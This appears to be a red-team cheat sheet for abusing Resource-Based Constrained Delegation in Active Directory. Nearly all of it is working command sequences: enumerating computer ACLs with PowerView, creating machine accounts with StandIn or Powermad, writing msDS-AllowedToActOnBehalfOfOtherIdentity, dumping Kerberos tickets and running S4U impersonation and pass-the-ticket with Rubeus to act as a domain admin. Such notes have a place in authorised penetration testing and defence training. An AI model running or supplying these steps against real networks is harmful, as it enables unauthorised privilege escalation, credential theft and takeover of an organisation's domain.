* RBCD allows delegation on the target rather then the source.

`ms-DS-AllowedToActOnBehalfOfOtherIdentity`

* To modify this attribute you need a privilege on the computer object
    * WriteProperty
    * GenericAll
    * GenericWrite
    * WriteDacl

* A user might be able to create a new computer object in Active Directory and then set a SPN.
    * If they can't create a new computer, but are local admin to a machine, then this can be used.
* The write privileges the user has on the new computer can be used to configure RBCD to allow the SPN to impersonate any user against the victim computer. 
* A full S4U attack is conducted from the SPN to the new computer object for a user that has privileged access to the new computer object. Such as a DA. 
* Then perform a PTT and impersonate the user. 


# Enumerating domain computers and their ACL

* With PowerView:

```
powershell Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll|WriteDacl" -and $_.SecurityIdentifier -match "S-1-5-21-569305411-121244042-2357301523-[\d]{4,10}" }
```

# Enumerating if you can add computers to domain

```
powershell Get-DomainObject -Identity "DC=<DC>" -Properties ms-DS-MachineAccountQuota
```

# Attack path - you have local admin on a machine already

## Get SID of computer you have elevated privileges on

```
powershell Get-DomainComputer -Identity <computer name> -Properties objectSid
```

## Create a security descriptor with the SID. 

```
powershell $sd = New-Object Security.AccessControl.RawSecurityDescriptor "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;<SID>)"; $sddb = New-Object byte[] ($sd.BinaryLength); $sd.GetBinaryForm($sddb, 0); Get-DomainComputer -Identity "<computername>" | Set-DomainObject -Set @{'msDS-AllowedToActOnBehalfOfOtherIdentity' = $sddb} -Verbose
```

* The SID needs to be the SID of the domain computer you are local admin to. 
* The `Get-Domain-Computer -Identity` value is the server you have WriteProperty rights to. This is the server where the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute is being set on. 


## Perform S4U impersonation

* Use the machine account on the computer you control to perform S4U impersonation with a TGT or hash (RC4/AES).

```
Rubeus.exe triage
Rubeus.exe dump /luid:<luid> /service:krbtgt /nowrap
Rubeus.exe s4u /user:<machine account> /impersonateuser:<user to impersonate> /msdsspn:<SPN> /ticket:<TGT>
```

## Then pass the ticket into a logon session

```
Rubeus.exe createnetonly /program:<program> /domain:<domain> /username:<username> /password:<fakepassword> /ticket:<ticket>
```
# Attack path - You create a new machine in AD

## Create a new computer

```
StandIn.exe --computer <computername> --make
```

```
import-module powermad
New-MachineAccount -MachineAccount <computername> -Password $(ConvertTo-SecureString '<computer password>' -AsPlainText -Force) -Verbose
```

## Calculate the hash

```
Rubeus.exe hash /password:<password> /user:<computername>$ /domain:<domain>
```

## GetTGT for the added computer

```
Rubeus.exe asktgt /user:<computer>$ /aes256:<hash> /nowrap
```

## Create a security descriptor with the SID. 

```
powershell $sd = New-Object Security.AccessControl.RawSecurityDescriptor "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;<SID>)"; $sddb = New-Object byte[] ($sd.BinaryLength); $sd.GetBinaryForm($sddb, 0); Get-DomainComputer -Identity "<computername>" | Set-DomainObject -Set @{'msDS-AllowedToActOnBehalfOfOtherIdentity' = $sddb} -Verbose
```

* The SID needs to be the SID of the domain computer you created
* The `Get-Domain-Computer -Identity` value is the server you have WriteProperty rights to. This is the server where the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute is being set on. 



## Perform S4U impersonation

* Use the machine account on the computer you control to perform S4U impersonation with a TGT or hash (RC4/AES).

```
Rubeus.exe s4u /user:<machine account> /impersonateuser:<user to impersonate> /msdsspn:<SPN> /ticket:<TGT>
```

## Then pass the ticket into a logon session

```
Rubeus.exe createnetonly /program:<program> /domain:<domain> /username:<username> /password:<fakepassword> /ticket:<ticket>
```


# Clean up

```
powershell Get-DomainComputer -Identity <computer> | Set-DomainObject -Clear msDS-AllowedToActOnBehalfOfOtherIdentity
```



